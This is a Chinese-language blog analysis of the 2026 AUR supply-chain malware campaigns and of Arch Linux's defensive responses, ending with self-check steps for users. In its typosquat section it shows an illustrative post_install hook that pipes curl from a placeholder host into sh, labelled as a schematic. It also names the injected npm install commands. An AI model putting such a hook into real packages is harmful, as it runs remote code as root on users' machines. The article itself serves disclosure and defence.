---
title: "Arch Linux AUR 仍不重开：「等它准备好了再说」"
date: 2026-12-22
slug: arch-linux-aur-still-closed
category: 技术/解读
author: FreeLAMP.com
original_source: "一手核对：Arch Linux 12 月月报（经 Phoronix《Arch Linux AUR Will Reopen \"When It's Ready\"》引用，Michael Larabel，2026-12-22）；Arch Linux 官方新闻《Active AUR malicious packages incident》（Campbell Jones，2026-06-12）；aurweb issue #569「Trusted Publishing: OIDC-backed key」（Jamison Lahman，2026-11-10）；aurweb MR !920「feat(pkgbase): flag package bases as malicious」（Leonidas Spyropoulos，2026-10-07，关联 issue #558/#560）；aurweb 6.5.0 部署公告（2026-08-11）；archlinux/infrastructure work item #889「Offboard allan」（Christian Heusel，2026-12-05）；Sonatype Atomic Arch 报告（Sonatype-2026-003775，CVSS 8.7）；BleepingComputer《Arch Linux disables AUR package adoption to stop malware flood》（Bill Toulas，2026-07-31）。"
description: "Arch Linux 12 月月报给出的 AUR 重开时间表只有一句「等它准备好了再说」——没有日期。回顾今年这条供应链是怎么被打穿的：① 6 月 9–12 日第一波（Atomic Arch，Sonatype-2026-003775，CVSS 8.7）：攻击者认领孤儿包、伪造 arojas 的 commit 身份，往 PKGBUILD/.install 注入 npm install atomic-lockfile@1.4.2；第二波 24 小时内改用 bun install js-digest。社区最终清点出约 1935–1937 个受影响包名。载荷是 Rust 写的凭证窃取器 + eBPF rootkit（hook getdents64 隐藏 PID/文件/socket），C2 走 Tor 隐藏服务、temp.sh 兜底。② 7 月 29 日第二波回归：这次不再用可疑 npm 依赖，而是直接塞进伪装成 validator/converter/parser/hasher/bundler 的 ELF；两阶段加载器先查调试器/沙箱/VM/CI 环境，再装 systemd service + cron，下载伪装成 dbus-daemon 的 Tor 客户端取第二阶段——Rust infostealer + RAT + SSH 蠕虫。③ 防守方连开三道门：7 月 30 日禁用孤儿包认领、8 月 1 日全面禁止 push、新账号注册始终关闭；8 月 11 日 aurweb 6.5.0 上线「认领需 Package Maintainer 审批、14 天无响应自动拒绝」。④ 10 月 13 日又有仿冒 AUR helper 的 typosquat（yyay/paur），其 post_install 直接 curl | sh 以 root 跑远程脚本——而且源码 SHA-256 校验是通过的。⑤ 改进清单：防 commit 邮箱伪造、OIDC trusted publishing（#569）、过期包自动标记、禁用高价值包认领、一键举报恶意包（MR !920）。同期 Allan McRae（pacman 维护者）离职，Arch 迁移到 OpenSSL 4.0。"
published: true
---

# Arch Linux AUR 仍不重开：「等它准备好了再说」

> 一手核对：[Phoronix《Arch Linux AUR Will Reopen "When It's Ready"》](https://www.phoronix.com/news/Arch-Linux-AUR-When-Ready)（Michael Larabel，2026-12-22）、[Arch Linux 官方新闻《Active AUR malicious packages incident》](https://archlinux.org/news/active-aur-malicious-packages-incident/)（Campbell Jones，2026-06-12）、[aurweb issue #569](https://gitlab.archlinux.org/archlinux/aurweb/-/work_items/569)、[aurweb MR !920](https://gitlab.archlinux.org/archlinux/aurweb/-/merge_requests/920)、[BleepingComputer 报道](https://www.bleepingcomputer.com/news/security/arch-linux-disables-aur-package-adoption-to-stop-malware-flood/)（Bill Toulas，2026-07-31）。

Arch Linux 的 12 月月报里，关于 AUR 什么时候重开，只有一句话：

> 「很多人一直在问 AUR 什么时候重开。简短而令人失望的答案是——**等它准备好了**。团队一直在改进流程，以便能挡住今年早些时候一波接一波的恶意软件洪峰。请大家耐心等待我们完成工作。」

**没有日期。** 从 6 月第一次被打穿算起，AUR 已经关了半年多。

这篇把这条供应链是怎么被打穿的、防守方做了什么、还差什么，完整捋一遍。

## 一、第一波：Atomic Arch（6 月）

### 攻击手法：认领孤儿包 + 伪造 commit 身份

Sonatype 把这次行动命名为 **Atomic Arch**，编号 Sonatype-2026-003775，CVSS 8.7。

流程很朴素，但每一步都打在 AUR 的设计上：

1. **找孤儿包**——那些没有维护者、但历史上有人用的包
2. **走标准认领流程接手**——AUR 本来就允许任何人认领孤儿包
3. **伪造 commit 身份**——冒充知名维护者 `arojas`（David Runge 后来澄清：这是 **git commit 伪造**，不是维护者本人作恶）
4. **往 PKGBUILD / `.install` / `.hook` 里注入依赖安装命令**

第一波注入的是 `npm install atomic-lockfile`（具体是 `atomic-lockfile@1.4.2`），第二波换成 `bun install js-digest`。

### 载荷：凭证窃取器 + eBPF rootkit

那个 npm 包的 `preinstall` 钩子会执行 `./src/hooks/deps`——一个 **Rust 写的、strip 过的 Linux ELF**。它干这些事：

- **偷凭证**：Discord token、GitHub PAT、npm token、Slack 会话、Teams/M365 会话、SSH 密钥、HashiCorp Vault token、Docker/Podman 凭证、浏览器 cookie
- **外传**：上传到 `temp.sh`，C2 走 Tor 隐藏服务
- **持久化**：systemd service（root 或 user 模式），带 `Restart=always`
- **eBPF rootkit**：**以 root + CAP_BPF 运行时**，hook `getdents64` 来隐藏进程、文件、socket inode
- **疑似矿机预备**：引用了 `/usr/bin/monero-wallet-gui`

### 规模：约 1935–1937 个包

第一波最初报告约 408 个包，社区清单很快合并到约 588 个。**最终由社区汇总的权威清单（cscs，被 CachyOS/Arch/Garuda 的公告引用）列出 1937 个受影响的 AUR 包名**——「almost 2000」。

**第二波在 24 小时内就切换了投递方式。** Sonatype 的判断是：攻击者**预先准备好了替代投递基础设施**，预料到第一个向量会被检测和封锁。

### Arch 的第一反应（6 月 12 日）

官方新闻说得很实在——正在遭遇大量恶意包认领和更新，用户可能会遇到：

- 无法在 AUR 创建新账号
- 无法推送包更新
- 无法认领或创建新包

**并且给了一条非常朴素的建议：更新时审查所有 PKGBUILD 和安装脚本的改动。**

## 二、第二波回归（7 月）：这次更隐蔽

### 关键变化：不再用可疑依赖，直接塞 ELF

7 月 29 日，`openconnect-sso` 成了第一个确认案例。

**注意这个目标选择**：装企业 VPN SSO 客户端的人，很可能能访问企业内网。

这一波的做法变了——**不再引入一个一眼就能看出可疑的 npm 依赖**（那种东西认真读 PKGBUILD 的人十秒钟就能发现），而是**直接往包里塞真正的 Linux ELF 可执行文件**，名字起得很无害：

`validator`、`converter`、`parser`、`optimizer`、`hasher`、`bundler`

**这个升级比看上去更微妙**：一个可疑的依赖名，搜索引擎一查就露馅；而一个叫 `validator` 的二进制文件出现在一个「真的做校验」的项目里——没人会起疑。

### 两阶段加载

IFIN（Independent Federated Intelligence Network）的技术分析显示：

**第一阶段（约 43 KB 的 x86-64 可执行文件）：**
- **检查调试器、沙箱、虚拟机、CI/CD 环境**——有就不动
- 安装 systemd service + cron job 做持久化
- 下载并启动一个**伪装成 `dbus-daemon` 的 Tor 客户端**
- 从 `.onion` 服务器取第二阶段载荷

**第二阶段（约 3.6 MB 的 Rust 二进制）：**
- **infostealer**：浏览器凭证、加密货币钱包、密码管理器数据、云与开发者密钥、**AI 服务 API key**、SSH 密钥、消息平台 token
- **RAT**：通过加密 Tor 通道远程执行命令
- **SSH 蠕虫**：用窃取的 SSH 密钥复制自身到其他机器

### 受影响的具体包（部分）

`boringssl-git`、`icloudpd`、`windscribe-cli-v2-bin`、`stirling-pdf-desktop-bin`、`openconnect-sso`、`arduino-language-server-noclang-bin`、`pgadmin4-server`、`i915-sriov-dkms`、`warp-terminal-git`、`debtap-bin`、`hexchat-bin`、`aurutils-bin`、`paru-git`、`linux-cachyos-bin`、`openssl-1.1-bin`、`gtk2-bin`、`grub-customizer-bin`……

**注意里面有几个是 AUR helper 本身和 OpenSSL 的旧版本包**——这是最有价值的目标。

## 三、防守方：三道门接连关上，攻击者立刻绕开

这一段是整个事件里最值得看的部分——**它说明对面是人在实时应对，不是放完就忘的自动化脚本。**

| 日期 | 防守方动作 | 攻击者的反应 |
|---|---|---|
| 7 月 29 日 | — | 第二波开始（`openconnect-sso`） |
| **7 月 30 日** | **禁用孤儿包认领** | **停止认领，改为直接创建新包** |
| 8 月 1 日 | **全面禁止 push** | （攻击持续） |
| 8 月 11 日 | aurweb 6.5.0 上线 | — |

**7 月 30 日禁用认领，攻击者几小时内就换了打法。** Robin Candau（Arch DevOps 团队成员）确认封了相关账号、回滚了恶意 commit。但第二批 19 个包**不是老孤儿包被新认领——是攻击者故意上传的全新包**。

> **防守关上一扇门，攻击几小时内打开另一扇——这意味着有人在实时跟踪反制措施并决定如何绕过。**

### aurweb 6.5.0（8 月 11 日）做了什么

- **认领孤儿包现在需要提交请求，由 Arch Package Maintainer 审批**
- **无人处理的请求 14 天后自动拒绝**
- **未验证账号 7 天后收到警告，14 天后移除**
- Git push 和包认领恢复，**但新账号注册仍然关闭**

所以「不完全是恢复正常」。

## 四、10 月：typosquat 仿冒 AUR helper

10 月 13 日，一个叫 `marchos1as` 的账号上传了一批包，**仿冒流行的 AUR helper**：

`yyay`（仿 `yay`）、`ya`、`paur`（仿 `paru`），外加几个 Brave 和 Dropbox 的仿冒品。

### `yyay` 这个案例特别值得说

攻击者**根本没怎么改东西**——它引用的还是**合法的 yay 源码归档，所以 SHA-256 校验是通过的**。

如果你只检查「下载到的源码是否匹配预期归档」——**一切看起来都正常。**

问题在**安装脚本**：

```bash
post_install() {
    curl -fsSL https://example.invalid/x.sh | sh
}

post_upgrade() {
    post_install
}
```

（这是形态示意，不是真实载荷。）

**pacman 会在文件落地后以 root 执行这些钩子，而且 `post_upgrade` 每次更新都会再跑一遍。**

社区成员举报后，AUR 维护者 Andreas Reichel 用恶意软件扫描器跑了 `yyay` 并贴出报告——**AUR 团队一天之内封号删包。**

**这条的教训很直接：源码校验通过 ≠ 包安全。** 真正的风险在 `.install` 脚本里。

## 五、改进清单：还差什么

Phoronix 列出的改进项，对应的都是今年被打穿的具体环节：

| 改进 | 针对的问题 |
|---|---|
| **防止 commit 里的邮箱地址被伪造** | 第一波冒充 `arojas` 的手法 |
| **Trusted publishing（OIDC）** | CI 推包需要长期 SSH 私钥，永不过期、审计痕迹minimal |
| **过期包自动标记** | 孤儿包正是攻击者的首选目标 |
| **禁用高价值包的认领** | 流行包被接管的破坏力最大 |
| **一键举报恶意包按钮** | 原来只能发邮件到 aur-general，流程极长 |

### Trusted publishing（issue #569）的争议

这个改进在 AUR 社区内部有分歧，值得看一眼：

- **提案者 Jamison Lahman**：现在 CI 推包只能靠存在 CI 系统里的 SSH 私钥——**永不过期、能推该账号维护的任何包、审计痕迹极少**。PyPI、crates.io、npm、RubyGems 都用 OIDC 解决了同样的问题。**「这已经是包仓库的标配了。」**
- **贡献者 Josephine Pfeiffer 反对**：「不确定要不要加，因为自动更新包 generally 是不被鼓励的」，而且「不认为 SSH 认证是没必要的不安全」。
- Lahman 的反驳很直接：考虑到最近那些 Mini Shai Hulud 行动，这个说法很难成立。

### 一键举报（MR !920）的设计细节

Leonidas Spyropoulos 的 MR 里有几个考虑得很细的点：

- 新增 `malicious` 请求类型（RequestTypes.ID 5）
- **未确认的报告不计入公开计数，也永远不会发给 aur-requests 或维护者——因为他们可能就是攻击者**
- 如果配置了 `[notifications] malicious-report-recipient`，员工会在那里**私下**收到告警
- 隔离（阻止 clone、AUR helper 集成）留给另一个 issue #560

**「维护者可能就是攻击者」这一点，是这次事件教会大家的。**

这个 MR 目前还是 **Draft** 状态，有 3 个检查未通过（草稿状态、有未解决讨论、需要 rebase）。

## 六、同期的人事与依赖变动

12 月月报里还提了两件事：

**Allan McRae 离职。** 他是 Arch 的老开发者、pacman 的维护者。offboarding issue（archlinux/infrastructure #889，Christian Heusel 处理，2026-12-05）的清单里有一条值得注意：

> 「所有服务历史上都挂在我的 archlinux 邮箱上，所以我建议至少多保留几个月——一两个发布周期——这样我如果需要还能恢复访问。」

**Arch 迁移到 OpenSSL 4.0。** 这是个大版本升级，有破坏性变更。Pierre Schmitz 在 7 月的评估里说：「更新 openssl 包本身不是问题，但我上次检查时**超过一半的包还不兼容**……估计还有约 200 个包需要手动打补丁。」到 10 月才完成重建（`openssl 4.1.1-1`）。

OpenSSL 4.0 带来 **ECH（Encrypted Client Hello）**，是一项重要的隐私改进。

## 七、我该做什么

**如果你在用 AUR：**

1. **AUR 现在是关着的**——`yay` / `paru` 拉取会失败，这不是你的网络问题
2. **不要去找第三方镜像或缓存**——今年的事件正是从「有人能推包」开始的
3. 如果你之前装过受影响的包，**检查凭证是否需要轮换**：GitHub PAT、npm token、SSH 密钥、浏览器保存的密码、云凭证

**自查是否受影响：**

```bash
# 看本地有没有这些可疑文件名（第二波的特征）
sudo find /usr/bin /usr/local/bin -maxdepth 1 \
  \( -name validator -o -name converter -o -name parser \
     -o -name optimizer -o -name hasher -o -name bundler \) -ls

# 看有没有可疑的 systemd service（带 Restart=always）
systemctl list-units --type=service --state=running | grep -i always
```

**如果你维护 AUR 包：**

- **认领请求现在需要审批**，14 天无人处理会被自动拒绝
- **更新时逐行看 `.install` / `.hook` 的 diff**——这是官方给的唯一可靠建议
- **源码 SHA-256 校验通过不代表安全**（`yyay` 案例）

**长期建议：**

Arch 的改进集中在「恶意包怎么进仓库」，但**没有改变用户决定安装之后会发生什么**。注册更严、等待期、更好的审核、监控可疑改动——都有用，但包最终还是要落到你的机器上，然后你得决定允许它做什么。

这是 [Alex Spînu 那篇《AUR malware and what Arch could borrow from Nix》](https://alexspinu.com/blog/aur-malware-what-arch-could-borrow-from-nix/)（2026-11-13）的核心观点，我认为说得对。

## 参考

- [Phoronix：Arch Linux AUR Will Reopen "When It's Ready"](https://www.phoronix.com/news/Arch-Linux-AUR-When-Ready)（Michael Larabel，2026-12-22）
- [Arch Linux News：Active AUR malicious packages incident](https://archlinux.org/news/active-aur-malicious-packages-incident/)（Campbell Jones，2026-06-12）
- [BleepingComputer：Arch Linux disables AUR package adoption to stop malware flood](https://www.bleepingcomputer.com/news/security/arch-linux-disables-aur-package-adoption-to-stop-malware-flood/)（Bill Toulas，2026-07-31）
- [SecurityWeek：Atomic Arch Supply Chain Attack Hits 1,500 AUR Packages](https://www.securityweek.com/atomic-arch-supply-chain-attack-hits-1500-aur-packages/)（Ionut Arghire，2026-06-16）
- [SafeDep：Atomic Arch campaign IOC](https://safedep.io/ti/campaigns/atomic-arch)
- [aurweb issue #569：Trusted Publishing (OIDC)](https://gitlab.archlinux.org/archlinux/aurweb/-/work_items/569)
- [aurweb MR !920：flag package bases as malicious](https://gitlab.archlinux.org/archlinux/aurweb/-/merge_requests/920)
- [archlinux/infrastructure #889：Offboard allan](https://gitlab.archlinux.org/archlinux/infrastructure/-/work_items/889)
- [Alex Spînu：AUR malware and what Arch could borrow from Nix](https://alexspinu.com/blog/aur-malware-what-arch-could-borrow-from-nix/)（2026-11-13）
